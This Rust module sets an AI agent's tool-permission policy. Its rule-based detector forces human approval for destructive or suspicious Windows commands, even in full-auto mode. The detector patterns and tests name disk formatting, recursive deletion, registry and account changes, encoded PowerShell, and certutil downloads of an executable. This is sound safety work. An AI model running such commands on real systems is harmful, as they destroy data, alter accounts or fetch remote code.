// 工具权限策略。具体审批等待在 ToolContext 中执行，这里集中风险判断，
// 便于后续中心网关复用同一套能力模型。

use super::PermissionMode;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Risk {
    Read,
    Normal,
    High,
}

impl Risk {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Read => "read",
            Self::Normal => "normal",
            Self::High => "high",
        }
    }
}

pub fn should_confirm(mode: PermissionMode, risk: Risk) -> bool {
    match mode {
        PermissionMode::FullAuto => false,
        PermissionMode::HighRiskConfirm => risk == Risk::High,
        PermissionMode::EveryStepConfirm => risk != Risk::Read,
    }
}

/// 规则层高危命令识别：返回命中原因。
///
/// 这一层不看模型怎么描述任务，只看命令本身——命中即强制人工确认，
/// 即使权限模式是 full_auto。它是"双层安全"里不依赖模型判断的兜底，
/// 用来拦住格式化、删除系统目录、关机、改账户等不可逆操作。
pub fn dangerous_command(command: &str) -> Option<&'static str> {
    let cmd = command.to_ascii_lowercase();
    // token 化：把常见分隔符替换成空格，便于按词匹配。
    let norm: String = cmd
        .chars()
        .map(|c| if ",;|&()".contains(c) { ' ' } else { c })
        .collect();
    let padded = format!(" {} ", norm.split_whitespace().collect::<Vec<_>>().join(" "));
    let has = |p: &str| padded.contains(p);
    let starts = |p: &str| padded.trim_start().starts_with(p);

    if starts("format ") || has(" format /fs:") || has(" format c:") {
        return Some("格式化磁盘/分区");
    }
    if has(" diskpart") || starts("diskpart") {
        return Some("diskpart 磁盘操作");
    }
    if has(" bcdedit") || starts("bcdedit") {
        return Some("修改启动配置");
    }
    if has(" vssadmin delete") || has(" wbadmin delete") {
        return Some("删除系统备份/卷影副本");
    }
    if has(" cipher /w") {
        return Some("擦除磁盘空闲空间");
    }
    if has(" reg delete") || has(" reg add ") {
        return Some("修改注册表");
    }
    if has(" del /f") || has(" del /s") || has(" del /q") || has(" erase /f") {
        return Some("强制/递归删除文件");
    }
    if has(" rd /s") || has(" rmdir /s") || has(" remove-item -recurse") || has(" rm -rf") {
        return Some("递归删除目录");
    }
    if has(" shutdown") || has(" logoff") || has(" restart-computer") || has(" stop-computer") {
        return Some("关机/注销/重启");
    }
    if has(" net user") || has(" net localgroup") || has(" net group") {
        return Some("修改账户或用户组");
    }
    if has(" sc delete") || has(" sc stop") || has(" sc config") {
        return Some("修改/删除系统服务");
    }
    if has(" taskkill /f") || has(" taskkill /im explorer") {
        return Some("强制结束进程");
    }
    if has(" takeown") || has(" icacls ") {
        return Some("修改文件所有权/权限");
    }
    if has(" certutil -urlcache") || has(" bitsadmin /transfer") || has(" invoke-webrequest") {
        return Some("从网络下载并写入文件");
    }
    if has(" powershell -enc") || has(" -encodedcommand") || has(" mshta ") {
        return Some("混淆脚本执行");
    }
    if has(" enable-windowsoptionalfeature") || has(" disable-windowsoptionalfeature")
        || has(" dism /online")
    {
        return Some("修改系统组件");
    }
    None
}

pub fn max_steps(configured: u32) -> u32 {
    configured.clamp(1, super::MAX_AGENT_STEPS)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn permission_levels() {
        assert!(!should_confirm(PermissionMode::FullAuto, Risk::High));
        assert!(!should_confirm(PermissionMode::HighRiskConfirm, Risk::Normal));
        assert!(should_confirm(PermissionMode::HighRiskConfirm, Risk::High));
        assert!(should_confirm(PermissionMode::EveryStepConfirm, Risk::Normal));
        assert!(!should_confirm(PermissionMode::EveryStepConfirm, Risk::Read));
    }

    #[test]
    fn step_limit_is_bounded() {
        assert_eq!(max_steps(0), 1);
        assert_eq!(max_steps(999), super::super::MAX_AGENT_STEPS);
    }

    #[test]
    fn destructive_commands_always_need_confirmation() {
        for cmd in [
            "format D: /fs:ntfs",
            "diskpart",
            "shutdown /s /t 0",
            "reg delete HKLM\\Software\\X /f",
            "rd /s /q C:\\Windows\\Temp",
            "del /f /q C:\\temp\\a.txt",
            "net user test 123 /add",
            "sc delete SomeService",
            "taskkill /f /im explorer.exe",
            "certutil -urlcache -f http://x/a.exe a.exe",
            "powershell -enc ZWNobyBoaQ==",
        ] {
            assert!(dangerous_command(cmd).is_some(), "应判定为高危: {cmd}");
        }
    }

    #[test]
    fn ordinary_commands_are_not_blocked() {
        for cmd in [
            "start \"\" msedge",
            "ipconfig /all",
            "dir C:\\Users",
            "tasklist",
            "type %USERPROFILE%\\Desktop\\a.txt",
        ] {
            assert!(dangerous_command(cmd).is_none(), "不应判定为高危: {cmd}");
        }
    }
}
